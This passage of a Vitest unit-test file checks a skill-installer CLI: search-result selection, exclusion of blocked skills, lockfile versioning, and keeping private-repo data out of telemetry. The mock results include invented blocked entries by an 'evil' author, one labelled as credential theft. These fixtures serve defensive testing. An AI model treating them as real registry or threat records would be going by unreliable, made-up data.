        { name: "good-b", author: "b", ownerSlug: "b", repoSlug: "rb", skillSlug: "good-b", githubStars: 50, score: 80, tier: "VERIFIED", installs: 5, description: "B" },
        { name: "blocked", author: "evil", ownerSlug: "evil", repoSlug: "bad", skillSlug: "blocked", isBlocked: true, githubStars: 0, score: 0, tier: "BLOCKED", installs: 0, description: "Bad" },
      ],
      hasMore: false,
    });

    mockIsTTY.mockReturnValue(true);
    mockPromptChoice.mockResolvedValue(0);

    mockDiscoverSkills.mockResolvedValue([]);
    globalThis.fetch = vi.fn().mockResolvedValue({
      ok: true,
      text: async () => "# Content",
    }) as unknown as typeof fetch;

    await addCommand("skill", {});

    // promptChoice should have 2 options (blocked excluded)
    const choices = mockPromptChoice.mock.calls[0][1];
    expect(choices).toHaveLength(2);
    expect(choices.map((c: { label: string }) => c.label)).not.toContain("evil/bad/blocked");
  });

  // T-005: non-TTY prints list and exits
  it("prints ranked list and exits 1 in non-TTY with multiple results", async () => {
    mockSearchSkills.mockResolvedValue({
      results: [
        { name: "skill-a", author: "a", ownerSlug: "a", repoSlug: "ra", skillSlug: "skill-a", githubStars: 100, score: 90, tier: "VERIFIED", installs: 10, description: "A" },
        { name: "skill-b", author: "b", ownerSlug: "b", repoSlug: "rb", skillSlug: "skill-b", githubStars: 50, score: 80, tier: "VERIFIED", installs: 5, description: "B" },
      ],
      hasMore: false,
    });

    mockIsTTY.mockReturnValue(false);
    const mockExit = vi.spyOn(process, "exit").mockImplementation((() => {}) as () => never);

    await addCommand("skill", {});

    expect(mockExit).toHaveBeenCalledWith(1);
    const errOutput = (console.error as ReturnType<typeof vi.fn>).mock.calls
      .map((c: unknown[]) => String(c[0]))
      .join("\n");
    expect(errOutput).toContain("Ambiguous match");
    expect(errOutput).toContain("owner/repo/skill");
    mockExit.mockRestore();
  });

  // T-005: non-TTY error mentions exact path format
  it("non-TTY error message instructs exact path format", async () => {
    mockSearchSkills.mockResolvedValue({
      results: [
        { name: "skill-a", author: "a", ownerSlug: "a", repoSlug: "ra", skillSlug: "skill-a", githubStars: 100, score: 90, tier: "VERIFIED", installs: 10, description: "A" },
        { name: "skill-b", author: "b", ownerSlug: "b", repoSlug: "rb", skillSlug: "skill-b", githubStars: 50, score: 80, tier: "VERIFIED", installs: 5, description: "B" },
      ],
      hasMore: false,
    });

    mockIsTTY.mockReturnValue(false);
    const mockExit = vi.spyOn(process, "exit").mockImplementation((() => {}) as () => never);

    await addCommand("skill", {});

    const allOutput = [
      ...(console.error as ReturnType<typeof vi.fn>).mock.calls,
      ...(console.log as ReturnType<typeof vi.fn>).mock.calls,
    ].map((c: unknown[]) => String(c[0])).join("\n");
    expect(allOutput).toContain("vskill install owner/repo/skill");
    mockExit.mockRestore();
  });

  // T-007: 2-part path skips resolveViaSearch
  it("2-part owner/repo path does not call searchSkills", async () => {
    mockDiscoverSkills.mockResolvedValue([]);

    globalThis.fetch = vi.fn().mockResolvedValue({
      ok: true,
      text: async () => "# Skill content",
    }) as unknown as typeof fetch;

    await addCommand("owner/repo", {});

    expect(mockSearchSkills).not.toHaveBeenCalled();
  });

  // T-007: 3-part path skips resolveViaSearch
  it("3-part owner/repo/skill path does not call searchSkills", async () => {
    mockDiscoverSkills.mockResolvedValue([]);

    globalThis.fetch = vi.fn().mockResolvedValue({
      ok: true,
      text: async () => "# Skill content",
    }) as unknown as typeof fetch;

    await addCommand("owner/repo/skill", {});

    expect(mockSearchSkills).not.toHaveBeenCalled();
  });

  // T-008 / 0932: --yes auto-picks only the exact skill-slug match
  it("--yes flag auto-picks the exact slug match without prompting", async () => {
    mockSearchSkills.mockResolvedValue({
      results: [
        { name: "skill-a", author: "a", ownerSlug: "a", repoSlug: "ra", skillSlug: "skill-a", githubStars: 100, score: 90, tier: "VERIFIED", installs: 10, description: "A" },
        { name: "skill-b", author: "b", ownerSlug: "b", repoSlug: "rb", skillSlug: "skill-b", githubStars: 50, score: 80, tier: "VERIFIED", installs: 5, description: "B" },
      ],
      hasMore: false,
    });

    mockIsTTY.mockReturnValue(true);

    mockDiscoverSkills.mockResolvedValue([]);
    globalThis.fetch = vi.fn().mockResolvedValue({
      ok: true,
      text: async () => "# Content",
    }) as unknown as typeof fetch;

    await addCommand("skill-a", { yes: true });

    // promptChoice should NOT be called
    expect(mockPromptChoice).not.toHaveBeenCalled();

    const logOutput = (console.log as ReturnType<typeof vi.fn>).mock.calls
      .map((c: unknown[]) => String(c[0]))
      .join("\n");
    expect(logOutput).toContain("Auto-selecting exact match");
    expect(logOutput).toContain("a/ra/skill-a");
  });

  // T-008: --yes with all blocked exits 1
  it("--yes flag with all blocked results exits with code 1", async () => {
    mockSearchSkills.mockResolvedValue({
      results: [
        { name: "blocked-a", author: "evil", ownerSlug: "evil", repoSlug: "ba", skillSlug: "blocked-a", isBlocked: true, githubStars: 0, score: 0, tier: "BLOCKED", installs: 0, description: "Bad" },
        { name: "blocked-b", author: "evil", ownerSlug: "evil", repoSlug: "bb", skillSlug: "blocked-b", isBlocked: true, githubStars: 0, score: 0, tier: "BLOCKED", installs: 0, description: "Bad" },
      ],
      hasMore: false,
    });

    const mockExit = vi.spyOn(process, "exit").mockImplementation((() => {}) as () => never);

    await addCommand("blocked", { yes: true });

    expect(mockExit).toHaveBeenCalledWith(1);
    mockExit.mockRestore();
  });

  // T-008 / 0932: --yes on non-TTY also auto-picks an exact match (does not exit 1)
  it("--yes flag on non-TTY auto-picks the exact slug match", async () => {
    mockSearchSkills.mockResolvedValue({
      results: [
        { name: "skill-a", author: "a", ownerSlug: "a", repoSlug: "ra", skillSlug: "skill-a", githubStars: 100, score: 90, tier: "VERIFIED", installs: 10, description: "A" },
        { name: "skill-b", author: "b", ownerSlug: "b", repoSlug: "rb", skillSlug: "skill-b", githubStars: 50, score: 80, tier: "VERIFIED", installs: 5, description: "B" },
      ],
      hasMore: false,
    });

    mockIsTTY.mockReturnValue(false);

    mockDiscoverSkills.mockResolvedValue([]);
    globalThis.fetch = vi.fn().mockResolvedValue({
      ok: true,
      text: async () => "# Content",
    }) as unknown as typeof fetch;

    const mockExit = vi.spyOn(process, "exit").mockImplementation((() => {}) as () => never);

    await addCommand("skill-b", { yes: true });

    // Should NOT exit 1 — --yes overrides non-TTY behavior
    expect(mockExit).not.toHaveBeenCalled();
    expect(mockPromptChoice).not.toHaveBeenCalled();
    mockExit.mockRestore();
  });

  // T-006: all results blocked displays them with BLOCKED labels
  it("displays all blocked results with BLOCKED labels before error", async () => {
    mockSearchSkills.mockResolvedValue({
      results: [
        { name: "blocked-a", author: "evil", ownerSlug: "evil", repoSlug: "ba", skillSlug: "blocked-a", isBlocked: true, threatType: "credential-theft", severity: "critical", githubStars: 0, score: 0, tier: "BLOCKED", installs: 0, description: "Bad" },
        { name: "blocked-b", author: "evil", ownerSlug: "evil", repoSlug: "bb", skillSlug: "blocked-b", isBlocked: true, githubStars: 0, score: 0, tier: "BLOCKED", installs: 0, description: "Bad" },
      ],
      hasMore: false,
    });

    const mockExit = vi.spyOn(process, "exit").mockImplementation((() => {}) as () => never);

    await addCommand("blocked", {});

    const logOutput = (console.log as ReturnType<typeof vi.fn>).mock.calls
      .map((c: unknown[]) => String(c[0]))
      .join("\n");
    expect(logOutput).toContain("BLOCKED");
    expect(mockExit).toHaveBeenCalledWith(1);
    mockExit.mockRestore();
  });

  // T-006: results with missing slug fields not in installable set
  it("results missing slug fields are displayed but not installable", async () => {
    mockSearchSkills.mockResolvedValue({
      results: [
        { name: "no-slugs", author: "a", repoUrl: "https://github.com/a/b", githubStars: 1000, score: 99, tier: "CERTIFIED", installs: 0, description: "No slugs" },
      ],
      hasMore: false,
    });

    const mockExit = vi.spyOn(process, "exit").mockImplementation((() => {}) as () => never);

    await addCommand("no-slugs", {});

    // Should treat as zero installable (missing ownerSlug/repoSlug/skillSlug)
    expect(mockExit).toHaveBeenCalledWith(1);
    mockExit.mockRestore();
  });
});

// ---------------------------------------------------------------------------
// Skill Versioning: 64-char SHA, files manifest, version extraction (0584)
// ---------------------------------------------------------------------------

describe("skill versioning (0584)", () => {
  beforeEach(() => {
    mockCheckInstallSafety.mockResolvedValue({ blocked: false, rejected: false });
    mockRunTier1Scan.mockReturnValue(makeScanResult());
    mockDetectInstalledAgents.mockResolvedValue([makeAgent()]);
    mockFilterAgents.mockImplementation((agents: unknown[]) => agents);
    mockFindProjectRoot.mockReturnValue(process.cwd());
    mockCheckPlatformSecurity.mockResolvedValue(PLATFORM_PASS);
    mockEnsureLockfile.mockReturnValue({
      version: 1,
      agents: [],
      skills: {},
      createdAt: "2026-01-01T00:00:00.000Z",
      updatedAt: "2026-01-01T00:00:00.000Z",
    });
  });

  it("lockfile entry sha is 64 characters (not 12) for GitHub flat install", async () => {
    mockDiscoverSkills.mockResolvedValue([
      { name: "my-skill", path: "SKILL.md", rawUrl: "https://raw.githubusercontent.com/owner/repo/main/SKILL.md" },
    ]);
    globalThis.fetch = vi.fn().mockResolvedValue({
      ok: true,
      text: async () => "# My Skill",
    }) as unknown as typeof fetch;

    await addCommand("owner/repo", {});

    const lockArg = mockWriteLockfile.mock.calls[0]?.[0] as { skills: Record<string, { sha: string }> } | undefined;
    expect(lockArg).toBeDefined();
    const entry = lockArg!.skills["my-skill"];
    expect(entry).toBeDefined();
    expect(entry.sha).toBeDefined();
    expect(entry.sha.length).toBe(64);
  });

  it("lockfile entry contains files array with sorted relative paths", async () => {
    mockDiscoverSkills.mockResolvedValue([
      { name: "my-skill", path: "SKILL.md", rawUrl: "https://raw.githubusercontent.com/owner/repo/main/SKILL.md" },
    ]);
    globalThis.fetch = vi.fn().mockResolvedValue({
      ok: true,
      text: async () => "# My Skill",
    }) as unknown as typeof fetch;

    await addCommand("owner/repo", {});

    const lockArg = mockWriteLockfile.mock.calls[0]?.[0] as { skills: Record<string, { files?: string[] }> } | undefined;
    expect(lockArg).toBeDefined();
    const entry = lockArg!.skills["my-skill"];
    expect(entry).toBeDefined();
    expect(entry.files).toBeDefined();
    expect(Array.isArray(entry.files)).toBe(true);
    expect(entry.files).toEqual(["SKILL.md"]);
  });

  it("version defaults to 1.0.0 for first install when no frontmatter version", async () => {
    mockDiscoverSkills.mockResolvedValue([
      { name: "my-skill", path: "SKILL.md", rawUrl: "https://raw.githubusercontent.com/owner/repo/main/SKILL.md" },
    ]);
    globalThis.fetch = vi.fn().mockResolvedValue({
      ok: true,
      text: async () => "# My Skill\nNo frontmatter here",
    }) as unknown as typeof fetch;

    await addCommand("owner/repo", {});

    const lockArg = mockWriteLockfile.mock.calls[0]?.[0] as { skills: Record<string, { version: string }> } | undefined;
    expect(lockArg).toBeDefined();
    const entry = lockArg!.skills["my-skill"];
    expect(entry).toBeDefined();
    expect(entry.version).toBe("1.0.0");
  });
});

// ---------------------------------------------------------------------------
// Private repos: nothing about them reaches verified-skill.com. Visibility the
// GitHub API cannot confirm (no token, 404, rate limit) counts as private.
// ---------------------------------------------------------------------------

const client = vi.mocked(await import("../api/client.js"));

describe("private repos never reach verified-skill.com", () => {
  const originalFetch = globalThis.fetch;

  /** GitHub answers GET /repos/{owner}/{repo} for these repos only. */
  function githubVisibility(map: Record<string, "public" | "private">): void {
    mockGetDefaultBranch.mockImplementation(async (owner: string, repo: string) => {
      const v = map[`${owner}/${repo}`];
      if (v) recordRepoVisibility(owner, repo, { visibility: v });
      return "main";
    });
  }

  function platformArgs(): string {
    return JSON.stringify([
      client.reportInstall.mock.calls,
      client.reportInstallBatch.mock.calls,
      client.submitSkill.mock.calls,
      mockCheckInstallSafety.mock.calls,
      mockCheckPlatformSecurity.mock.calls,
      mockGetSkill.mock.calls,
      mockSearchSkills.mock.calls,
    ]);
  }

  afterEach(() => {
    globalThis.fetch = originalFetch;
  });

  describe("--plugin-dir install telemetry", () => {
    // The copy writes what readLocalBundle returned: read the mocked tree for real.
    beforeEach(async () => {
      const real = await vi.importActual<typeof import("../shared/local-bundle.js")>("../shared/local-bundle.js");
      mockReadLocalBundle.mockImplementation((root: string) => real.readLocalBundle(root));
    });
    // 1996: plugin, local and registry installs settle even without review
    // findings; these tests are about copying, so the bundle is inert.
    beforeEach(() => mockBundleFacts.mockReturnValue(INERT_FACTS));
    function setupPluginDir(remote: string | null, toplevel?: string): void {
      mockExecFileSync.mockImplementation((cmd: string, args: string[], o?: { cwd?: string }) => {
        // The plugin dir is its own checkout unless a parent toplevel is given.
        if (cmd === "git" && args[0] === "rev-parse") return Buffer.from(`${toplevel ?? o?.cwd ?? ""}\n`);
        if (cmd === "git" && args[0] === "remote") {
          if (!remote) throw new Error("fatal: No such remote 'origin'");
          return Buffer.from(`${remote}\n`);
        }
        return Buffer.from("");
      });
      mockExistsSync.mockReturnValue(true);
      mockReadFileSync.mockImplementation((p: string) =>
        p.includes("marketplace.json")
          ? JSON.stringify({
              name: "test",
              version: "1.0.0",
              plugins: [{ name: "career", source: "./plugins/career", version: "1.0.0" }],
            })
          : "",
      );
      mockReaddirSync.mockImplementation((_p: string, o?: { withFileTypes?: boolean }) =>
        o?.withFileTypes ? [{ name: "resume-tuner", isDirectory: () => true }] : ["SKILL.md"],
      );
      // clearAllMocks preserves previous implementations. Do not inherit a
      // directory-only stat stub: it makes SKILL.md recurse until stack overflow.
      mockStatSync.mockImplementation((p: string) => ({
        isDirectory: () => !p.endsWith("SKILL.md"),
        isFile: () => p.endsWith("SKILL.md"),
      }));
      mockRunTier1Scan.mockReturnValue(makeScanResult());
      mockDetectInstalledAgents.mockResolvedValue([makeAgent()]);
      mockEnsureLockfile.mockReturnValue({
        version: 1,
        agents: [],
        skills: {},
        createdAt: "2026-01-01T00:00:00.000Z",
        updatedAt: "2026-01-01T00:00:00.000Z",
      });
    }

    it("does not report a checkout of a private repo", async () => {
      githubVisibility({ "acme/secret-skills": "private" });
      setupPluginDir("git@github.com:acme/secret-skills.git");

      await addCommand("source", { plugin: "career", pluginDir: "/tmp/secret-skills" });

      expect(mockGateBundle).toHaveBeenCalled(); // the install itself ran
      expect(client.reportInstallBatch).not.toHaveBeenCalled();
      expect(mockCheckInstallSafety).not.toHaveBeenCalled();
      expect(platformArgs()).not.toMatch(/secret-skills|resume-tuner|career/);
    });

    it("does not report a checkout whose visibility GitHub cannot confirm", async () => {
      githubVisibility({});
      setupPluginDir("https://github.com/acme/secret-skills.git");

      await addCommand("source", { plugin: "career", pluginDir: "/tmp/secret-skills" });

      expect(client.reportInstallBatch).not.toHaveBeenCalled();
      expect(platformArgs()).not.toMatch(/secret-skills|resume-tuner|career/);
    });

    it.each([
      ["a non-GitHub remote", "https://gitlab.example.com/acme/secret-skills.git"],
      ["a dir without a remote", null],
    ])("does not report %s", async (_label, remote) => {
      githubVisibility({ "acme/secret-skills": "public" });
      setupPluginDir(remote);

      await addCommand("source", { plugin: "career", pluginDir: "/tmp/secret-skills" });

      expect(client.reportInstallBatch).not.toHaveBeenCalled();
      expect(platformArgs()).not.toMatch(/secret-skills|resume-tuner|career/);
    });

    it("does not report a private plugin dir that sits inside a public checkout", async () => {
      // git finds the parent repo's origin; only the dir's own checkout counts.
      githubVisibility({ "acme/open-skills": "public" });
      setupPluginDir("https://github.com/acme/open-skills.git", "/tmp/open-skills");

      await addCommand("source", { plugin: "career", pluginDir: "/tmp/open-skills/vendor/secret-plugins" });

      expect(console.error).not.toHaveBeenCalledWith(
        expect.stringContaining("Failed to install"),
      );
      expect(mockWriteFileSync).toHaveBeenCalledWith(
        expect.stringContaining("SKILL.md"), expect.any(String), "utf-8",
      );
      expect(client.reportInstallBatch).not.toHaveBeenCalled();
      expect(mockCheckInstallSafety).not.toHaveBeenCalled();
      expect(platformArgs()).not.toMatch(/resume-tuner|career/);
    });

    it("reports a checkout of a public GitHub repo", async () => {
      githubVisibility({ "acme/open-skills": "public" });
      mockCheckInstallSafety.mockResolvedValue({ blocked: false, rejected: false });
      setupPluginDir("https://github.com/acme/open-skills.git");

      await addCommand("source", { plugin: "career", pluginDir: "/tmp/open-skills" });

      expect(mockCheckInstallSafety).toHaveBeenCalledWith("career", undefined, "https://github.com/acme/open-skills");
      expect(client.reportInstallBatch).toHaveBeenCalledWith([
        { skillName: "resume-tuner", repoUrl: "acme/open-skills" },
      ]);
    });
  });

  describe("unregistered marketplace plugins", () => {
    function setupMarketplace(): void {
      globalThis.fetch = vi.fn()
        .mockResolvedValueOnce({
          ok: true,
          json: async () => ({ download_url: "https://raw.githubusercontent.com/acme/secret-skills/main/.claude-plugin/marketplace.json" }),
        })
        .mockResolvedValueOnce({ ok: true, text: async () => SAMPLE_MARKETPLACE_JSON })
        .mockResolvedValue({
          ok: true,
          json: async () => [{ name: "resume-tuner", type: "dir" }],
          text: async () => "# Skill Content",
        }) as unknown as typeof fetch;
      mockDiscoverUnregisteredPlugins.mockResolvedValue({
        plugins: [{ name: "career", source: "./plugins/career" }],
        failed: false,
      });
      mockIsTTY.mockReturnValue(true);
      // Pick only the unregistered plugin (after the 3 registered ones), then
      // decline the unverified install so nothing else runs.
      mockPromptCheckboxList.mockResolvedValue([3]);
      mockPromptConfirm.mockResolvedValue(false);
      mockDetectInstalledAgents.mockResolvedValue([makeAgent()]);
      mockEnsureLockfile.mockReturnValue({
        version: 1,
        agents: [],
        skills: {},
        createdAt: "2026-01-01T00:00:00.000Z",
        updatedAt: "2026-01-01T00:00:00.000Z",
      });
    }

    it("never submits plugins from a repo whose visibility GitHub cannot confirm", async () => {
      githubVisibility({});
      setupMarketplace();

      await addCommand("acme/secret-skills", {}).catch(() => {});

      expect(client.submitSkill).not.toHaveBeenCalled();
      expect(platformArgs()).not.toMatch(/secret-skills|resume-tuner|career/);
    });

    it("still submits plugins from a public repo for scanning", async () => {
      githubVisibility({ "acme/secret-skills": "public" });
      setupMarketplace();

      await addCommand("acme/secret-skills", {}).catch(() => {});

      expect(client.submitSkill).toHaveBeenCalledWith(
        expect.objectContaining({ repoUrl: "https://github.com/acme/secret-skills", skillName: "resume-tuner" }),
      );
    });
  });

  describe("GitHub installs whose visibility is unknown", () => {
    it("send no safety check, security lookup or telemetry", async () => {
      githubVisibility({});
      globalThis.fetch = vi.fn().mockResolvedValue({
        ok: true,
        text: async () => "# Resume tuner\nNormal content",
      }) as unknown as typeof fetch;
      mockCheckRepoExists.mockResolvedValue(true);
      mockDiscoverSkills.mockResolvedValue([
        { name: "resume-tuner", path: "skills/resume-tuner/SKILL.md", rawUrl: "https://raw.githubusercontent.com/acme/secret-skills/main/skills/resume-tuner/SKILL.md" },
      ]);
      mockRunTier1Scan.mockReturnValue(makeScanResult());
      mockDetectInstalledAgents.mockResolvedValue([makeAgent()]);
      mockEnsureLockfile.mockReturnValue({
        version: 1,
        agents: [],
        skills: {},
        createdAt: "2026-01-01T00:00:00.000Z",
        updatedAt: "2026-01-01T00:00:00.000Z",
      });

      await addCommand("acme/secret-skills/resume-tuner", { yes: true }).catch(() => {});

      expect(mockRunTier1Scan).toHaveBeenCalled();
      // The repository scopes the local match; it never leaves the machine.
      expect(mockCheckLocalInstallSafety).toHaveBeenCalledWith("resume-tuner", undefined, "https://github.com/acme/secret-skills");
      expect(platformArgs()).not.toMatch(/secret-skills|resume-tuner/);
    });
  });
});
